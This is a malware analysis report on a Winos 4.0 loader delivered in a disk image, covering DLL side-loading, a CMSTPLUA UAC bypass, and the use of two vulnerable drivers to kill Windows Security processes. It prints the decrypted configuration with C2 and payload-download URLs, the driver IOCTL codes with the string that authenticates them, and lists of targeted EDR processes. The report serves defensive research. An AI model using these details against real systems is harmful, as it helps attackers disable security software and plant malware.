# Winos 4.0 Loader Delivered in a Disk Image Container Loads Two Vulnerable Drivers to Terminate Windows Security Processes

- **Classification:** `TLP:CLEAR`
- **Report Date:** December 27, 2026
- **Scope:** Forensic analysis, comprehensive reverse engineering, and isolated dynamic verification (Run-1 through Run-5)

| At a Glance | |
|---|---|
| File | `32-PAN-JJHWG6500Z_A9C8D42B_3692.img` (4,063,232 bytes) |
| SHA-256 | `fae6e33bf9d9e2f8c07bd2864970c3816704189747774a39b7ea1a5f4e347ea0` |
| Malware | Winos 4.0 / ValleyRAT loader, high confidence |
| Active Window | Until December 21, 2026 |
| Vulnerable Drivers | `RCFlCtrl.sys` and `ardrv.sys` |
| C2 | `shjwnq[.]cc`, TCP/443 and TCP/80 (answered by lab sinkhole) |

---

## Key Findings

- A disk image file (`.img`) reportedly received via WhatsApp abuses a legitimate Evernote application to side-load a malicious DLL, which we identify as a **Winos 4.0** loader with high confidence.
- The loader only executes prior to December 21, 2026. After that date, it exits silently, making routine detonation tests appear clean.
- Within its active window, the loader elevates to High Integrity without triggering a UAC prompt, loads a vulnerable kernel driver into Ring-0, and terminates Windows Security components. Termination of the Microsoft Defender engine or real third-party EDR products was not observed during our testing.
- No malware process accessed any of the 14 WhatsApp and browser decoy files during Run-3. All network traffic was intercepted by the lab sinkhole, so live C2 commands and subsequent-stage payloads were never retrieved.
- Both drivers, `RCFlCtrl.sys` and `ardrv.sys`, are listed on LOLDrivers but do not appear in the Microsoft Vulnerable Driver Blocklist version `10.0.29545.0` that we audited, meaning blocking them requires custom WDAC or App Control for Business policies.

---

## Case Summary

This investigation began with a 4.06 MB disk image, `32-PAN-JJHWG6500Z_A9C8D42B_3692.img`, which the submitter reported receiving via WhatsApp. A user mounting the image sees only a single visible file, `JJHWG6500Z.exe`. That file is a legitimate, digitally signed Evernote executable, but hidden alongside it is `EnCRaSHreP.dll`, an unsigned library compiled on December 16, 2026 that is automatically loaded when the executable runs.

During the first two test runs on December 27, 2026, the binary exited in roughly 2.4 seconds without dropping files or generating network traffic. The cause was a hardcoded expiration date of `2026-12-21` embedded in the loader's configuration. After rolling the test machine's clock back to December 18, 2026 (Run-3), the loader's early execution chain ran to completion.

In under four seconds, the loader copied itself into a randomly named hidden directory under `C:\Users\Public\` and abused the `CMSTPLUA` COM interface to elevate to High Integrity without a UAC prompt. Roughly 13 seconds later, it loaded the vulnerable kernel driver `RCFlCtrl.sys` and used it to terminate `SecurityHealthSystray.exe` once and `SecurityHealthService.exe` four times, each time Windows restarted the service. In follow-up testing (Run-5) with two decoy processes named after Avast components, the loader also loaded a second driver, `ardrv.sys`, and terminated both decoy processes.

The primary process was then guarded by a companion `rundll32.exe` process: if either was terminated, the other immediately respawned it. The loader repeatedly attempted to contact `shjwnq[.]cc` over TCP ports 80 and 443, and approximately every 60 seconds attempted to download `hdsnjksdn.bat` from Alibaba Cloud OSS. Because the lab network was isolated, the loader only received and executed FakeNet-NG's default HTML response. The true contents of the batch script, live C2 commands, and final payload remain unknown. We also found no mechanism that automatically restarts the loader after a system reboot.

---

## Methodology and Limitations

Analysis was conducted iteratively by combining static examination inside a clean analysis virtual machine with isolated dynamic observation in a Windows 10 Pro 22H2 FLARE-VM (build `10.0.19045.2965`) attached to a *host-only* network with no outbound gateway. All network traffic was redirected locally by FakeNet-NG (`192.0.2.123`) while telemetry was captured via Sysmon v15.22, Process Monitor, Wireshark/Dumpcap, PE-sieve, and Windows Event Logs (`System`, `Security`, `PowerShell`, `TaskScheduler`). No direct contact was made with external adversary infrastructure.

Several key limitations bound the scope of conclusions in this report:

1. **Isolated network environment:** All communication attempts to `shjwnq[.]cc` and `sharenlaona147258[.]oss-ap-northeast-1[.]aliyuncs[.]com` were answered by FakeNet-NG.

   Consequently, we did not capture live C2 commands or the genuine contents of `hdsnjksdn.bat`, so post-connection behavior (including whether the operator subsequently deploys WhatsApp session-stealing modules or a full RAT) could not be observed.
2. **System clock rollback and automatic resynchronization:** To bypass the `2026-12-21` expiration check, the Run-3 guest clock was set to `2026-12-18 10:00:00 WIB` (`03:00:00 UTC`).

   At `T+240.59 seconds` (`03:05:00.167 UTC`), the `vmtoolsd.exe` service automatically resynchronized the guest clock back to host time (`2026-12-27 04:19:58.511 UTC`) when a memory snapshot was taken (recorded in System Event ID 1).

   In addition, rolling the clock backward while Sysmon was already running introduced drift in the `UtcTime` field of certain Sysmon network events; accordingly, the entire chronology in this report was reconciled using absolute `System.TimeCreated` timestamps, PCAP `frame.time`, FakeNet-NG logs, and the `GetTickCount()` values embedded inside network payloads.
3. **Mark-of-the-Web (MotW) testing and absence of WhatsApp artifacts:** During the original Run-3 detonation, the sample was copied into the test machine without a `Zone.Identifier` *Alternate Data Stream*.

   To close that gap, we conducted a dedicated test during Run-4 on Windows 10 build `10.0.19045.2965` (`KB5026361`) by synthetically attaching `Zone.Identifier` (`ZoneId=3`) to a copy of the `.img` container before mounting it.

   Meanwhile, the submitted evidence archive contained no WhatsApp databases or chat exports, so WhatsApp as the delivery channel rests solely on the submitter's account.
4. **Decoy verification coverage and follow-up empirical experiments (Run-4 & Run-5):** Out of 14 planted WhatsApp and browser decoy files, the post-detonation script only verified hashes for 8 files (7 unchanged; 1 Chrome file rotated normally on startup, consistent with Run-1 and Run-2), so we scanned all 7,954,951 rows of the Run-3 Process Monitor log against all 14 decoy paths and their associated profile directories.

   We also executed isolated Run-4 and Run-5 experiments to prove the bidirectional *mutual watchdog*, verify the conditional trigger for the second driver `ardrv.sys`, and extract the full RC4 key using Frida 17.

   Run-4 and Run-5 were launched from an already *elevated* session, so the loader's privilege check passed immediately and the `CMSTPLUA` UAC bypass was observed only during Run-3. The decoy processes in Run-5 merely used Avast component filenames; the actual Avast product was not installed on the test host.
5. **VMProtect obfuscation:** Parts of the primary control flow inside `EnCRaSHreP.dll` are protected by VMProtect in a dedicated section (`.添加`), while 1,174 custom functions in `.text` were successfully identified and key routines (including the RC4 decryptor, HP-Socket client, BYOVD module, tray icon cleaner, and stage-4 injection engine) were mapped through static analysis and dynamic instrumentation.

---

## Initial Access

### Spearphishing via Service — Reported (`T1566.003`)

According to the sample submitter, the container file `32-PAN-JJHWG6500Z_A9C8D42B_3692.img` was received through a WhatsApp message. We found no WhatsApp chat artifacts, browser logs, or download metadata in the submitted evidence package, so this delivery vector is recorded as reported context rather than a directly observed forensic fact.

Within the MITRE ATT&CK Enterprise framework, file delivery via a third-party messaging service outside corporate email infrastructure maps to `T1566.003` (*Spearphishing via Service*) rather than traditional email attachment delivery (`T1566.001`).

### Disk Image Container and Mark-of-the-Web Limitations

Binary structure inspection shows that the 4,063,232-byte `.img` container uses the UDF/ISO 9660 format and was mastered with `ImgBurn v2.5.8.0`, carrying an internal timestamp of `2026-12-17 13:31 UTC`. At the root level, the container presents only a single user-visible file, `JJHWG6500Z.exe`, while `EnCRaSHreP.dll` and the directory `a1c169ec-c5ac-44be-873b-36e82d3e955f` carry the *Hidden* attribute.

| File Inside `.img` | Size (B) | Attributes | Notes |
|---|---:|---|---|
| `JJHWG6500Z.exe` | 482,016 | Normal | Legitimate signed PE32 x86 by Evernote Corp. (`EvernoteTray.exe` v6.9.7.6770, compiled 2018-02-14) |
| `EnCRaSHreP.dll` | 2,962,944 | Hidden | Unsigned PE32 x86, VMProtect-protected, compiled 2026-12-16 17:50:44 UTC |
| `a1c169ec-.../{KBDBASH,KBDTAT,KBDTH2,comres}.dll` | 2,560–7,680 | Hidden | Four clean Windows system libraries |
| `a1c169ec-.../{*.inf, *.cfg, *.doc}` | 1,292–1,715 | Hidden | Three high-entropy files (`7.85–7.88`); purpose unknown |

Historically, threat actors used ISO or IMG containers to strip *Mark-of-the-Web* (MotW) when mounted as virtual drives. However, since Microsoft's November 2022 security update (`KB5019959` / `CVE-2022-41091`), Windows propagates security zone information from the ISO/IMG container to binaries accessed inside the mounted virtual volume.

In the original Run-3 test, `Zone.Identifier` queries returned `NAME NOT FOUND` because VM management tooling copied the sample without its ADS. To verify actual behavior on the FLARE-VM build (`Windows 10 Pro 22H2 build 10.0.19045.2965`, patched with May 2023 `KB5026361`), we ran a dedicated Run-4 test by attaching `Zone.Identifier` (`ZoneId=3`, `ReferrerUrl=https://web.whatsapp.com/`) to a copy of the `.img` file and mounting it to `E:` via `Mount-DiskImage`.

Empirical testing demonstrated that although files inside the UDF volume (`E:\JJHWG6500Z.exe` and `E:\EnCRaSHreP.dll`) do not possess an NTFS `:Zone.Identifier` ADS, **`IInternetSecurityManager::MapUrlToZone` dynamically returns `zone=3` (Internet Zone) for both files** when accessed directly from `E:`. Conversely, when `E:\JJHWG6500Z.exe` was copied out to NTFS via either PowerShell `Copy-Item` or `Shell.Application::CopyHere`, the zone reverted to `zone=0` with no ADS preserved.

Accordingly, the `.img` format does not automatically strip zone propagation on the tested OS build. This test only queried zone classification; we did not test whether SmartScreen actually displays a warning or blocks the validly signed Evernote binary.

Zone information can still be absent if the downloading client fails to write MotW onto the initial `.img` file, or if the victim copies the file out of the mounted volume before executing it.

Regarding the three high-entropy files inside the hidden folder `a1c169ec-c5ac-44be-873b-36e82d3e955f`, scanning the entire Run-3 Process Monitor log recorded zero accesses by any process, static analysis found no reference to the folder or filenames inside `EnCRaSHreP.dll`, and decryption attempts using both real RC4 keys (`AB2E4C78...` and `A9C8D42B5CDE2071CB0`) as well as the `QT5` keystream yielded no plaintext.

The presence of these three files alongside four benign Windows keyboard layout DLLs is noted as an open question consistent with automated image-builder *filler/padding* artifacts, although the possibility of unused fallback payloads cannot be completely ruled out.

---

## Execution

### User Execution and DLL Side-Loading (`T1204.002`, `T1574.001`)

When `E:\JJHWG6500Z.exe` was launched at `2026-12-18 03:00:59.581 UTC` (`T+0.00 s`, PID 3300, Medium integrity), the legitimate Evernote binary automatically searched for and loaded `E:\EnCRaSHreP.dll` from the same directory because `EnCrashRep*` functions are directly referenced in its import table. Sysmon Event ID 7 recorded loading of the unsigned library 247 milliseconds later (`03:00:59.828 UTC`).

In the current MITRE ATT&CK Enterprise matrix, DLL side-loading is consolidated under `T1574.001` (*Hijack Execution Flow: DLL*) following the deprecation and merger of `T1574.002` in version 17.

```text
2026-12-18 03:00:59.581 UTC | Sysmon EID 1 | PID 3300 (Medium) | E:\JJHWG6500Z.exe
2026-12-18 03:00:59.828 UTC | Sysmon EID 7 | PID 3300          | ImageLoaded=E:\encrashrep.dll Signed=false
2026-12-18 03:01:02.062 UTC | Sysmon EID 11| PID 3300          | C:\Users\Public\@@@yZqtgPePhS'~])=(,`]+8463443468\ENCrAsHReP.Dll
2026-12-18 03:01:02.109 UTC | Sysmon EID 11| PID 3300          | C:\Users\Public\@@@yZqtgPePhS'~])=(,`]+8463443468\ts_submit_job_with_try.exe
2026-12-18 03:01:02.574 UTC | Sysmon EID 1 | PID 4376 (High)   | C:\Windows\SysWOW64\DllHost.exe /Processid:{3E5FC7F9-9A51-4367-9063-A120244FBEC7}
2026-12-18 03:01:03.090 UTC | Sysmon EID 1 | PID 7412 (High)   | C:\Users\Public\@@@yZqtgPePhS'~])=(,`]+8463443468\ts_submit_job_with_try.exe
2026-12-18 03:01:20.658 UTC | Sysmon EID 1 | PID 7364 (High)   | C:\Windows\SysWOW64\cmd.exe /c start "" "C:\Windows\SYSWOW64\RUNDLL32.EXE" "...\ENCRASHREP.dll",_MicrosoftEdgeUpdateCore@16 "...\ts_submit_job_with_try.exe"
2026-12-18 03:01:20.701 UTC | Sysmon EID 1 | PID 7608 (High)   | C:\Windows\SysWOW64\rundll32.exe "...\ENCRASHREP.dll",_MicrosoftEdgeUpdateCore@16 "...\ts_submit_job_with_try.exe"
```

Leveraging a legitimate Evernote binary is designed to disguise initial execution from both the user and digital-signature-based allowlisting policies.

Once elevated, the same binary pair is relaunched from `C:\Users\Public\` under a freshly randomized masqueraded filename on every run (`ts_submit_job_with_try.exe` in Run-3, `CFDictionary.GetBoolean.exe` in Run-4 and Run-5A, and `iBEC_iBEC.v68.RELEASE.img.exe` in Run-5B), accompanied by randomized DLL filename casing generated via a Mersenne Twister PRNG (`mt19937`, `0x1001b6f0`) into variants such as `ENCrAsHReP.Dll`. The initial process from drive `E:\` exited at `T+3.64 s` (`03:01:03.218 UTC`, Sysmon EID 5).

The full observed execution flow and its separation from static-only capabilities are illustrated in Figure 1.

![Figure 1: Winos 4.0 loader attack chain](figures/fig01_rantai_serangan.png)

*Figure 1: Loader attack chain. T+ timestamps are drawn from Run-3; line styles distinguish observed, reported, and statically identified behaviors.*

### Decryption of Internal Winos 4.0 Configuration (`msedge_200_percent`)

Through Frida 17 instrumentation of the RC4 decryption routine at `0x100215f0` (Run-5), we recovered the 19-character RC4 key **`A9C8D42B5CDE2071CB0`** (its first eight characters `A9C8D42B` match the token embedded in the `.img` filename). By reversing the 520-character wide-hex string stored at exported symbol `?msedge_200_percent@...` (`0x10174020`), decrypting it with this RC4 key, and reversing the resulting GB18030-decoded output, the entire runtime configuration of the loader was recovered intact:

```text
|0BC1702EDC5B24D8C9A$hxxps://sharenlaona147258[.]oss-ap-northeast-1[.]aliyuncs[.]com/hdsnjksdn.bat@2026-12-21#
|A1:shjwnq[.]cc|o1:443|t1:1|S2:shjwnq[.]cc|o2:80|t2:1|p3:127.0.0.1|o3:450|t3:0
|dd:10|cl:30|fz:默认|bb:12170230|bz:2026.12.17|jp:0|bh:0|ll:0|dl:0|sh:0|kl:0|bd:0|
```

This configuration directly explains every observed runtime behavior:

| Key | Value | Meaning |
|---|---|---|
| Before `$` | `0BC1702EDC5B24D8C9A` | Primary mutex, exact reverse of the RC4 key |
| After `$` | URL `hdsnjksdn.bat` | Stage-3 download hosted on Alibaba Cloud OSS |
| `@...#` | `2026-12-21` | Hardcoded expiration date |
| `A1`, `o1`, `t1` | `shjwnq[.]cc`, `443`, `1` | Primary C2 over TCP/443 |
| `S2`, `o2`, `t2` | `shjwnq[.]cc`, `80`, `1` | Secondary C2 over TCP/80 |
| `p3`, `o3`, `t3` | `127.0.0.1`, `450`, `0` | Tertiary UDP/ARQ slot, disabled |
| `dd` | `10` | 10-second reconnect interval |
| `fz` | `默认` | Bot group (*Default*) |
| `bb` | `12170230` | Build version |
| `bz` | `2026.12.17` | Campaign date note |

### System Binary Proxy Execution and Windows Command Shell (`T1218.011`, `T1059.003`)

At `03:01:20.658 UTC` (`T+21.08 s`), the elevated process `ts_submit_job_with_try.exe` (PID 7412) invoked `SysWOW64\cmd.exe` (PID 7364) to spawn `SysWOW64\rundll32.exe` (PID 7608, High integrity, `T+21.12 s`). That `rundll32.exe` instance loaded the staged copy of `ENCRASHREP.dll` from `C:\Users\Public\` at export `_MicrosoftEdgeUpdateCore@16` (an export name masquerading as a Microsoft Edge update component), passing the full path of `ts_submit_job_with_try.exe` as its argument.

Additionally, beginning at `03:02:22.566 UTC` (`T+82.99 s`) and repeating roughly every 60 seconds (PIDs 8028, 6764, 2704, and 6536), PID 7412 executed `cmd.exe /c "C:\Users\<ANALYST_USER>\AppData\Local\Temp\~<32-digit>.Bat"` to run the downloaded stage-3 script and deleted the temporary batch file roughly 120 milliseconds later (Sysmon EID 23). As established in the Command and Control section, the file executed in the lab was strictly FakeNet-NG's default HTML response.

---

## Persistence

We observed no automatic cross-reboot persistence (*auto-start*) mechanism throughout Run-3. Pre- and post-detonation diffs across `HKCU\...\Run`, `HKLM\...\Run`, `RunOnce`, Startup folders, user services, and Task Scheduler revealed zero new malware auto-start entries. A single scheduled task named `\Internet Detector` encountered during inspection was confirmed to belong to the baseline FLARE-VM image (`StartBoundary` August 2025, `C:\Tools\internet_detector\internet_detector.exe`).

Three residual or session-level resilience artifacts must be carefully distinguished from reboot persistence:

1. **Kernel service `RCFlCtrl` (and conditionally `ardrv`) configured as *demand start* (`T1543.003`):** Service registration at `HKLM\SYSTEM\CurrentControlSet\Services\RCFlCtrl` (`Start = 3`, `Type = 1`) remains in the Registry alongside the dropped driver binary in `%TEMP%`, so the artifacts persist across reboots, but the service does not automatically restart the loader on boot without another process invoking it.
2. **Staging directory under `C:\Users\Public\`:** The `@@@`-prefixed directory marked *Hidden+ReadOnly*, containing the randomly renamed Evernote binary and `ENCrAsHReP.Dll`, remains on disk after execution.
3. **Companion `rundll32.exe` process — Observed Bidirectional *Mutual Watchdog* (Run-4 & Run-5):** Isolated forced-termination experiments empirically proved that the stage-2 process and `SysWOW64\rundll32.exe` (`_MicrosoftEdgeUpdateCore@16`, mutex `9F876116259BF0CB24A`) operate as a true bidirectional *mutual watchdog* during the active session, backed by the monitoring routine at `0x1001f5f0` (`CreateProcessW` + `WaitForSingleObject` + `OpenMutexW`):
   - **Direction 1 (`rundll32.exe` respawns Stage-2 — Run-5):** When `CFDictionary.GetBoolean.exe` (`PID 6344`) was forcefully terminated at `03:00:34.305 UTC` (Sysmon EID 5), `rundll32.exe` (`PID 6572`) immediately respawned it (`PID 6612`, `PPID 6572`, High integrity) at `03:00:34.338 UTC` — just **33 milliseconds** later.
   - **Direction 2 (Stage-2 respawns `rundll32.exe` — Run-4 & Run-5):** When `rundll32.exe` was forcefully terminated in steady state (Run-4, `PID 1344`), the stage-2 process (`PID 6080`) immediately relaunched it via `cmd.exe /c start ""` (`PID 6632` -> `rundll32.exe PID 6596`) within **0.91 seconds** (and within 10.56 seconds in Run-5 after the 15-second initialization delay at `0x10019329` elapsed).

Statically, the stage-4 receiver chain (`0x1001fdc0` and `0x1001f8e0..0x10020dc0`) inside `EnCRaSHreP.dll` is capable of caching `REG_BINARY` shellcode (`0xa44`-byte header + shellcode) to key **`HKCU\Console\0`**, patching the ASCII marker `FaCai2024` with a 4,768-byte configuration structure, writing that block to a **`REG_BINARY` value** named **`IpDates_i4`** under `HKLM\SOFTWARE`, and executing the shellcode either directly in memory or via **process hollowing** (`CreateProcessA(CREATE_SUSPENDED)` + `VirtualAllocEx(RWX)` + `WriteProcessMemory` + `GetThreadContext`/`SetThreadContext` + `ResumeThread`, coupled with a 3-second monitoring loop that re-injects if the host process terminates).

Across all offline tests (Run-3, Run-4, and Run-5), neither `HKCU\Console\0` nor the `IpDates_i4` value was ever written because no live C2 server delivered stage-4 shellcode.

---

## Privilege Escalation

### User Account Control Bypass via CMSTPLUA (`T1548.002`)

The initial process `JJHWG6500Z.exe` (PID 3300) ran at Medium integrity. After copying the binary pair into the staging directory `C:\Users\Public\@@@...` at `T+2.48 s`, the loader leveraged the COM Elevation Moniker `Elevation:Administrator!new:{3E5FC7F9-9A51-4367-9063-A120244FBEC7}` (`CMSTPLUA`) to elevate privileges without displaying a UAC prompt to the user.

```text
2026-12-18 03:01:02.574 UTC (T+2.99 s) | Sysmon EID 1 | PID 4376 | PPID 812  | IntegrityLevel=High
  Image:       C:\Windows\SysWOW64\dllhost.exe
  CommandLine: C:\Windows\SysWOW64\DllHost.exe /Processid:{3E5FC7F9-9A51-4367-9063-A120244FBEC7}

2026-12-18 03:01:03.090 UTC (T+3.51 s) | Sysmon EID 1 | PID 7412 | PPID 4376 | IntegrityLevel=High
  Image:       C:\Users\Public\@@@yZqtgPePhS'~])=(,`]+8463443468\ts_submit_job_with_try.exe
```

Figure 2 summarizes these process relationships. Sysmon Event ID 1 records a 516-millisecond interval between the elevated `DllHost.exe` spawn (`T+2.99 s`) and the launch of `ts_submit_job_with_try.exe` (`T+3.51 s`).

This High Integrity context served as the direct prerequisite for the next stage to interact with the Service Control Manager and load kernel drivers into Ring-0.

![Figure 2: Run-3 process tree](figures/fig02_pohon_proses.png)

*Figure 2: Run-3 process tree reconstructed from Sysmon Event IDs 1 and 5. Red indicates High Integrity processes. Dashed lines denote COM activation requests rather than parent-child relationships.*

Statically, encrypted hex strings in the `.rdata` section of `EnCRaSHreP.dll` also contain a fallback UAC bypass path using `HKCU\Software\Classes\ms-settings\shell\open\command`, `DelegateExecute`, and `\SYSTEM32\COMPUTERDEFAULTS.EXE`. This fallback path was never triggered during Run-3 (the `ms-settings` key was not created in the Registry) because the `CMSTPLUA` method succeeded.

---

## Defense Evasion

### Time-Based Sandbox Evasion (`T1497.003`)

During Run-1 and Run-2 (system date `2026-12-27`), `JJHWG6500Z.exe` consistently exited cleanly within 2.4 seconds. Frida API instrumentation on `EnCRaSHreP.dll` revealed the cause: after calling `Sleep(1000)` and creating mutex `0BC1702EDC5B24D8C9A`, the code invokes `GetLocalTime` and compares it via `SystemTimeToFileTime` against the hardcoded cutoff date `2026-12-21 00:00:00`.

```text
[EN] kernel32.dll!CreateMutexW(a2='0BC1702EDC5B24D8C9A') -> 0x378
[TIME_BYPASS] GetLocalTime orig=2026-12-27 11:12:59 -> SPOOFED to 2026-12-18 10:0:0
[SYSTIME_CHECK] SystemTimeToFileTime(2026-12-21 0:0:0)
[SYSTIME_CHECK] SystemTimeToFileTime(2026-12-18 10:0:0)
```

This expiration boundary yields an effective operational window of only ~4.25 days from the DLL's compile timestamp (`2026-12-16 17:50 UTC`), a common mechanism used to bound campaign binary lifespan and defeat automated sandbox detonations after a campaign concludes.

### Vulnerable Driver (BYOVD) `RCFlCtrl.sys` and Security Service Termination (`T1068`, `T1685`)

The most critical finding from our re-audit of the raw Run-3 telemetry is that the loader does not merely drop a driver file to disk—it **actively registers, loads, and invokes the vulnerable kernel driver `RCFlCtrl.sys` in Ring-0** to terminate Windows security services.

At `03:01:15.894 UTC` (`T+16.31 s`), Process Monitor recorded `ts_submit_job_with_try.exe` (PID 7412) writing the encrypted `QT5WEBENGINEWIDGETS` resource to temporary file `%TEMP%\661838338283776588488592.Qt5Xml` (107,160 bytes), decrypting it into a hidden extensionless binary `%TEMP%\661838338283776588488592` (`T+16.33 s`), and deleting `.Qt5Xml`. Twenty-seven milliseconds later, a cross-sensor event chain confirmed Ring-0 loading and process termination:

```text
[T+16.34 s | 03:01:15.921 UTC | System EID 7045]
  ServiceName: RCFlCtrl | ServiceType: kernel mode driver | StartType: demand start
  ImagePath:   C:\Users\<ANALYST_USER>\AppData\Local\Temp\661838338283776588488592

[T+16.36 s | 03:01:15.937 UTC | Sysmon EID 6 DriverLoad]
  ImageLoaded: C:\Users\<ANALYST_USER>\AppData\Local\Temp\661838338283776588488592
  Hashes:      SHA256=04BDCD0C70FB07E1C551BE3078CF0E82CF53DD4DBA3752B74E5DB4A715933D16
  Signed:      true | Signature: SGA Solutions Co.,Ltd. | SignatureStatus: Valid

[T+16.36 s | 03:01:15.937 UTC | Sysmon EID 10 ProcessAccess (2x: SecurityHealthSystray & SecurityHealthService)]
  SourceImage: C:\Users\Public\@@@...\ts_submit_job_with_try.exe (PID 7412)
  TargetImage: C:\Windows\system32\SecurityHealthService.exe (PID 7044) | GrantedAccess: 0x00000001
  CallTrace:   ...ntdll.dll+72adc [NtDeviceIoControlFile] | kernelbase.dll+117350 [DeviceIoControl]
               | kernel32.dll+1fc4b [DeviceIoControl] | encrashrep.dll+1c684 | encrashrep.dll+1a541f

[T+16.39 s | 03:01:15.968 UTC | System EID 7031]
  The Windows Security Service service terminated unexpectedly. It has done this 1 time(s).
  (Repeated at 03:02:17.155 [2nd, EID 7031], 03:02:32.864 [3rd, EID 7034], and 03:03:19.071 [4th, EID 7034])
```

All four terminations occurred within roughly a two-minute span (Figure 3).

Review of `drivers_post.txt` (`sc.exe query type= driver state= all`), collected more than 11 minutes after detonation, confirmed that the `RCFlCtrl` kernel driver remained active in `STATE: 4 RUNNING` inside kernel memory.

The primary proof that termination occurred via the kernel driver rather than from user mode is the return address `encrashrep.dll+0x1c684` in the Sysmon EID 10 *call trace*, which points immediately after the `DeviceIoControl` call using IOCTL code `0x85000158` and a 24-byte buffer containing the target PID alongside `RCFlCtrl.sys`'s internal authentication string `"rc_logd.exe"`.

`OpenProcess` is also absent from `EnCRaSHreP.dll`'s import table, though that observation does not stand alone: unexecuted stage-4 code references the API (`technical_appendix.md` Section 8), and how it is resolved has not been confirmed.

![Figure 3: Four Windows Security Service terminations](figures/fig03_penghentian_layanan.png)

*Figure 3: Four terminations of the Windows Security Service following driver load (UTC timestamps), plotted from Run-3 System and Sysmon logs.*

### Dual BYOVD Drivers, Targeted Process Lists, and Blocklist Status

Recovering the `.rdata` RC4 key (`AB2E4C78F3CA9A79BE1BB448B76E80DEBB382858`) revealed why the loader embeds two separate vulnerable kernel drivers in `.rsrc`: each targets a distinct list of AV/EDR products and is loaded conditionally based on the security software discovered running on the victim host:

| | `RCFlCtrl.sys` (primary driver) | `ardrv.sys` (secondary driver) |
|---|---|---|
| Origin | SGA Solutions | OPSWAT AppRemover v4.3.31.1 |
| Resource | `QT5WEBENGINEWIDGETS`, 107,160 B | `QT5WEBENGINECORE`, 17,224 B |
| SHA-256 | `04bdcd0c...` | `6b208ce6...` |
| Termination Command | IOCTL `0x85000158`, with string `"rc_logd.exe"` | IOCTL `0x00222000`, 4-byte PID buffer at `0x1001c660` |
| Target List | 2,682 bytes (`0x1015cea0`), >220 entries | 457 bytes (`0x1015c6f8`), 49 entries |
| Observed | Run-3, Run-4, and Run-5 | Run-5 only (conditional) |
| Terminated Processes | `SecurityHealthSystray.exe` 1x and `SecurityHealthService.exe` (Windows Security Service) 4x | Decoy processes `aswEngSrv.exe` and `AFWSERV.exe` |
| LOLDrivers | Listed, added 2026-10-25<br>UUID `a7d2a088-b00b-4f5c-96ca-7a98070dddd5`<br>IOCTL `0x85000158`, HVCI: *unknown* | Listed, added 2026-06-19, `CVE-2026-36425`<br>UUID `9eb0156e-4c43-487f-be8c-40a7b19a4279`<br>IOCTL `0x2420031` (loader uses `0x00222000`), HVCI: *unknown*; older variant `HVCI TRUE` |
| Microsoft blocklist `v10.0.29545.0` | **Not listed.** Filename, SHA-256, SHA-1, Authentihash `7a91bee0...`, and publisher not found in `DriverPolicy_Enforced.xml` | **Not listed.** Filename, SHA-256, Authentihash `40d9ef78...`, and publisher not found in `DriverPolicy_Enforced.xml` |

Security products targeted across both embedded lists:

| Driver | Product | Example Process Names |
|---|---|---|
| `RCFlCtrl.sys` | Windows Defender / Microsoft Defender for Endpoint | `MsMpEng`, `SecurityHealthService`, `SecurityHealthSystray`, `MsSense`, `SenseIR`, `MpDefenderCoreService` |
| `RCFlCtrl.sys` | CrowdStrike Falcon | `CSFalconService`, `WindowsSensor` |
| `RCFlCtrl.sys` | SentinelOne | `SentinelAgent`, `SentinelServiceHost` |
| `RCFlCtrl.sys` | Palo Alto Cortex XDR / Traps | `CyveraService`, `TrapsAgent` |
| `RCFlCtrl.sys` | Smadav (Indonesian local antivirus) | `SMADAVPROTECT32`, `SMADAVPROTECT64`, `SMRTP`, `SMADAV-UPDATER` |
| `RCFlCtrl.sys` | Others | Sophos, Bitdefender, Kaspersky, ESET, Trend Micro, McAfee/Trellix, FortiClient, Cylance, Carbon Black, Acronis, AhnLab V3, ALYac, Cisco AMP, K7 |
| `ardrv.sys` | Gen Digital: Avast, AVG, Norton; plus Symantec Endpoint Protection | `AFWSERV`, `ASWENGSRV`, `AVASTSVC`, `AVGSVC`, `NORTONSVC`, `CCSVCHST`, `SMC`, `ICARUS` |

These lists represent targeted processes, not processes proven to be successfully terminated. For `RCFlCtrl.sys`, only `SecurityHealthSystray.exe` and `SecurityHealthService.exe` were observed terminating; termination of the Defender engine (`MsMpEng`) or third-party EDR agents was not observed.

`ardrv.sys` was not loaded in Run-3 because none of its targeted products were present on the VM. In Run-5, when we launched two decoy processes named `aswEngSrv.exe` and `AFWSERV.exe` inside the isolated FLARE-VM, the loader automatically decrypted `QT5WEBENGINECORE`, registered the `ardrv` kernel service (`TYPE: 1 KERNEL_DRIVER`, `STATE: 4 RUNNING`), and terminated both decoy processes from Ring-0.

Both LOLDrivers entries are shown in Figure 4 and Figure 5.

This blocklist finding carries major defensive implications: relying solely on the default Microsoft Vulnerable Driver Blocklist is insufficient to prevent either driver from loading (on the FLARE-VM test host, HVCI and `VulnerableDriverBlocklistEnable` were likewise disabled).

![Figure 4: RCFlCtrl.sys entry on LOLDrivers](figures/fig04a_loldrivers_rcflctrl.png)

![Figure 4: RCFlCtrl.sys entry on LOLDrivers](figures/fig04b_loldrivers_rcflctrl_hash.png)

*Figure 4: Two screenshot excerpts from the RCFlCtrl.sys page on LOLDrivers captured December 27, 2026: driver overview (top) and sample hashes (bottom). The SHA-256 matches the driver observed in this case [2].*

![Figure 5: ardrv.sys entry on LOLDrivers](figures/fig05_loldrivers_ardrv_hash.png)

*Figure 5: Screenshot of sample entry 6 on the ardrv.sys page on LOLDrivers captured December 27, 2026. The SHA-256 and MD5 match the secondary driver in this case [3].*

### Orphaned System Tray Icon Cleaner (Static Capability)

Disassembly of block `0x10017c10..0x100180d3` revealed a visual anti-detection routine complementing the BYOVD module: when an antivirus tray process (such as `SecurityHealthSystray.exe`) is forcefully terminated from kernel mode, Windows Explorer normally leaves an orphaned icon in the *notification area* until the user hovers the cursor over it. The loader enumerates windows belonging to the target PID (`EnumWindows`, `FindWindowExW(HWND_MESSAGE)`, `EnumChildWindows`), queries the icon rectangle via `Shell_NotifyIconGetRect`, and cleanly removes the orphaned icon using `Shell_NotifyIconW(NIM_DELETE = 2)` so the disappearance of the security tray icon goes unnoticed by the user.

### Retraction of UI Monitoring and Keylogging Claims

Contrary to initial analysis that interpreted imports of `SetWindowsHookExW`, `GetAsyncKeyState`, `BitBlt`, and `OLEACC.dll!AccessibleObjectFromWindow` as evidence of keylogging, screen capture, and browser DOM scraping capabilities, static disassembly verification in the analysis VM proved that every call site for those four APIs in `.text` originates strictly from statically linked **Microsoft MFC** library code (MFC's thread-local `WH_MSGFILTER` and `WH_CBT` hooks, `Ctrl+Tab`/`PageUp`/`PageDown` handling in `CPropertySheet::PreTranslateMessage`, `CWnd` MSAA accessibility support, and `CDC` icon-drawing routines).

